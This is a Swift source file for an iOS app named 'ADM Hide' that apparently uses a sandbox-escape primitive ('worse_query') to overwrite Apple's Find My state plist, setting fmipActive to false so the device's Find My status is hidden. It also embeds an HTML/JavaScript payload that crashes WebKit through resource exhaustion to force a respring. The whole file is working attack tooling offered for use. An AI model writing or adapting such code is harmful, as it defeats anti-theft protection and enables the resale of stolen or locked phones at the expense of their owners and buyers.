import SwiftUI
import WebKit
import Security
import Darwin

// 目标: 两个可能的位置 (同行 MiXFiles 用的是 Preferences 复数 + 大写文件名)
let FMIP_TARGETS: [(dir: String, file: String)] = [
    ("/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.icloud.findmydevice.managed/Library/Preferences", "FMIPStateInfo.plist"),
    ("/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.icloud.findmydevice.managed/Library/Preference", "fmipstateinfo.plist")
]
let FALLBACK_GROUP = "group.com.admhide.tool"

// 动态获取签名里实际授予的 App Group（iOS SDK 不公开 SecTask，走 dlopen/dlsym）
func effectiveGroup() -> String? {
    guard let sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY) else { return nil }
    defer { dlclose(sec) }
    typealias CreateFn = @convention(c) (CFAllocator?) -> CFTypeRef?
    typealias CopyFn = @convention(c) (CFTypeRef?, CFString, UnsafeMutablePointer<Unmanaged<CFError>?>?) -> CFTypeRef?
    guard let createSym = dlsym(sec, "SecTaskCreateFromSelf"),
          let copySym = dlsym(sec, "SecTaskCopyValueForEntitlement") else { return nil }
    let create = unsafeBitCast(createSym, to: CreateFn.self)
    let copy = unsafeBitCast(copySym, to: CopyFn.self)
    guard let task = create(nil),
          let val = copy(task, "com.apple.security.application-groups" as CFString, nil) else { return nil }
    let groups = (val as? NSArray) as? [String] ?? []
    guard !groups.isEmpty else { return nil }
    // 优先使用包含原名的, 否则用第一个
    return groups.first(where: { $0.contains("admhide") }) ?? groups.first!
}

struct ContentView: View {
    @State var log: String = "就绪。\n"
    @State var busy = false

    var body: some View {
        VStack(spacing: 12) {
            Text("ADM Hide").font(.largeTitle).bold()
            Text("一键隐藏 ID / 关闭查找状态").font(.subheadline).foregroundColor(.gray)

            Button(action: { runHide() }) {
                Text("一键隐藏")
                    .font(.title2).bold()
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color.red)
                    .foregroundColor(.white)
                    .cornerRadius(12)
            }.disabled(busy)

            Button(action: { runCheck() }) {
                Text("检查沙盒")
                    .font(.headline)
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color.orange)
                    .foregroundColor(.white)
                    .cornerRadius(12)
            }.disabled(busy)

            Button(action: { runRestore() }) {
                Text("恢复备份")
                    .font(.headline)
                    .frame(maxWidth: .infinity)
                    .padding()
                    .background(Color.blue)
                    .foregroundColor(.white)
                    .cornerRadius(12)
            }.disabled(busy)

            ScrollView {
                Text(log)
                    .font(.system(.caption, design: .monospaced))
                    .frame(maxWidth: .infinity, alignment: .leading)
                    .padding()
            }
            .background(Color(.secondarySystemBackground))
            .cornerRadius(8)
        }
        .padding()
    }

    // 诊断
    func runCheck() {
        busy = true
        log += ">>> 检查开始\n"
        // 1) 签名中的 App Group entitlement（iOS SDK 不公开 SecTask，走 dlsym）
        let sec = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY)
        if let secHandle = sec {
            typealias CreateFn = @convention(c) (CFAllocator?) -> CFTypeRef?
            typealias CopyFn = @convention(c) (CFTypeRef?, CFString, UnsafeMutablePointer<Unmanaged<CFError>?>?) -> CFTypeRef?
            if let createSym = dlsym(secHandle, "SecTaskCreateFromSelf") {
                let create = unsafeBitCast(createSym, to: CreateFn.self)
                if let task = create(nil) {
                    if let copySym = dlsym(secHandle, "SecTaskCopyValueForEntitlement") {
                        let copy = unsafeBitCast(copySym, to: CopyFn.self)
                        if let val = copy(task, "com.apple.security.application-groups" as CFString, nil) {
                            let groups = (val as? NSArray) as? [String] ?? []
                            log += "[OK] 签名里的 App Group: \(groups)\n"
                            log += "     使用 group: \(effectiveGroup() ?? "无")\n"
                        } else {
                            log += "[失败] 签名中没有 App Group 权限! (签名工具剥了)\n"
                        }
                    }
                }
            } else {
                log += "[信息] 此系统无 SecTask 符号，跳过签名检查\n"
            }
            dlclose(secHandle)
        }
        let fm = FileManager.default
        if let grpURL = fm.containerURL(forSecurityApplicationGroupIdentifier: effectiveGroup() ?? FALLBACK_GROUP) {
            log += "[OK] App Group 容器: \(grpURL.path)\n"
        } else {
            log += "[失败] containerURL 空\n"
        }
        // 检查两个目标文件
        for t in FMIP_TARGETS {
            let h = worse_query(t.dir, effectiveGroup() ?? FALLBACK_GROUP, false, true)
            if h < 0 {
                log += "[路径] \(t.dir) 令牌失败(code \(h))\n"
            } else {
                let p = t.dir + "/" + t.file
                let exists = fm.fileExists(atPath: p)
                log += "[路径] \(t.file) \(exists ? "存在 ✅" : "不存在")  (dir 可访问)\n"
                worse_query_release(h)
            }
        }
        busy = false
    }

    func backupURL(for file: String) -> URL {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask)[0]
            .appendingPathComponent(file + ".bak")
    }

    // 修改 plist: fmipActive -> false (同行 MiXFiles 的做法, 保留其他键)
    func runHide() {
        busy = true
        log += ">>> 开始隐藏\n"
        let fm = FileManager.default
        var touched = false
        for t in FMIP_TARGETS {
            let h = worse_query(t.dir, effectiveGroup() ?? FALLBACK_GROUP, false, true)
            if h < 0 {
                log += "[跳过] \(t.dir) 令牌失败(code \(h))\n"
                continue
            }
            let p = t.dir + "/" + t.file
            if fm.fileExists(atPath: p) {
                do {
                    // 备份
                    try? fm.removeItem(at: backupURL(for: t.file))
                    try fm.copyItem(atPath: p, toPath: backupURL(for: t.file).path)
                    log += "[OK] 已备份 \(t.file)\n"
                    // 解析并修改
                    if let data = fm.contents(atPath: p) {
                        var plist: [String: Any]? = nil
                        do {
                            plist = try PropertyListSerialization.propertyList(from: data, options: [], format: nil) as? [String: Any]
                        } catch {
                            log += "[提示] 原文件解析失败, 重建新 plist\n"
                        }
                        var dict = plist ?? [:]
                        dict["fmipActive"] = false
                        dict["fmipLostModeType"] = dict["fmipLostModeType"] ?? 0
                        let nd = try PropertyListSerialization.data(fromPropertyList: dict, format: .xml, options: 0)
                        try nd.write(to: URL(fileURLWithPath: p), options: .atomic)
                        log += "[OK] \(t.file) 已改写: fmipActive=false\n"
                        touched = true
                    }
                } catch {
                    log += "[失败] \(t.file): \(error.localizedDescription)\n"
                }
            } else {
                log += "[提示] \(p) 不存在\n"
            }
            worse_query_release(h)
        }
        // 都不存在: 在第一个路径创建 false 文件 (同行的 modify 兜底)
        if !touched {
            let t = FMIP_TARGETS[0]
            let h = worse_query(t.dir, effectiveGroup() ?? FALLBACK_GROUP, false, true)
            if h >= 0 {
                do {
                    let dict: [String: Any] = ["fmipActive": false, "fmipLostModeType": 0]
                    let nd = try PropertyListSerialization.data(fromPropertyList: dict, format: .xml, options: 0)
                    try nd.write(to: URL(fileURLWithPath: t.dir + "/" + t.file), options: .atomic)
                    log += "[OK] 已创建 \(t.file) (fmipActive=false)\n"
                } catch {
                    log += "[失败] 创建文件: \(error.localizedDescription)\n"
                }
                worse_query_release(h)
            }
        }
        log += ">>> 触发界面重启 (respring)...\n"
        respring()
        busy = false
    }

    // 恢复: 从备份还原所有
    func runRestore() {
        busy = true
        log += ">>> 开始恢复\n"
        let fm = FileManager.default
        for t in FMIP_TARGETS {
            let bak = backupURL(for: t.file)
            guard fm.fileExists(atPath: bak.path) else { continue }
            let h = worse_query(t.dir, effectiveGroup() ?? FALLBACK_GROUP, false, true)
            if h < 0 { log += "[跳过] \(t.dir) 令牌失败\n"; continue }
            do {
                try? fm.removeItem(atPath: t.dir + "/" + t.file)
                try fm.copyItem(at: bak, to: URL(fileURLWithPath: t.dir + "/" + t.file))
                log += "[OK] 已恢复 \(t.file)\n"
            } catch {
                log += "[失败] \(error.localizedDescription)\n"
            }
            worse_query_release(h)
        }
        busy = false
    }

    // respring (源自 Erosion, GPL-3.0)
    func respring() {
        DispatchQueue.main.asyncAfter(deadline: .now() + 0.3) {
            let web = WKWebView(frame: .zero)
            if let win = UIApplication.shared.connectedScenes
                .compactMap({ $0 as? UIWindowScene }).first?.windows.first {
                win.addSubview(web)
            }
            let html = """
            <html><body><iframe id="f" srcdoc="" sandbox="allow-scripts"></iframe>
            <script>
            const f=document.getElementById('f');
            f.srcdoc=`<html><body><script>
            const c=document.createElement('div');
            c.style.cssText='perspective:1px;perspective-origin:9999999% 9999999%;';
            document.body.appendChild(c);
            for(let i=0;i<500;i++){let d=document.createElement('div');
            d.style.cssText='position:absolute;width:100vw;height:100vh;backdrop-filter:blur(100px);-webkit-backdrop-filter:blur(100px);transform:translate3d(100000px,100000px,'+i+'px) rotateY(90deg);';
            c.appendChild(d);}
            setInterval(()=>{navigator.share({title:'R',text:'R'.repeat(100000)}).catch(()=>{});
            let x=new Uint8Array(10485760);crypto.getRandomValues(x);},0);
            <\\/script></body></html>`;
            </script></body></html>
            """
            web.loadHTMLString(html, baseURL: nil)
        }
    }
}
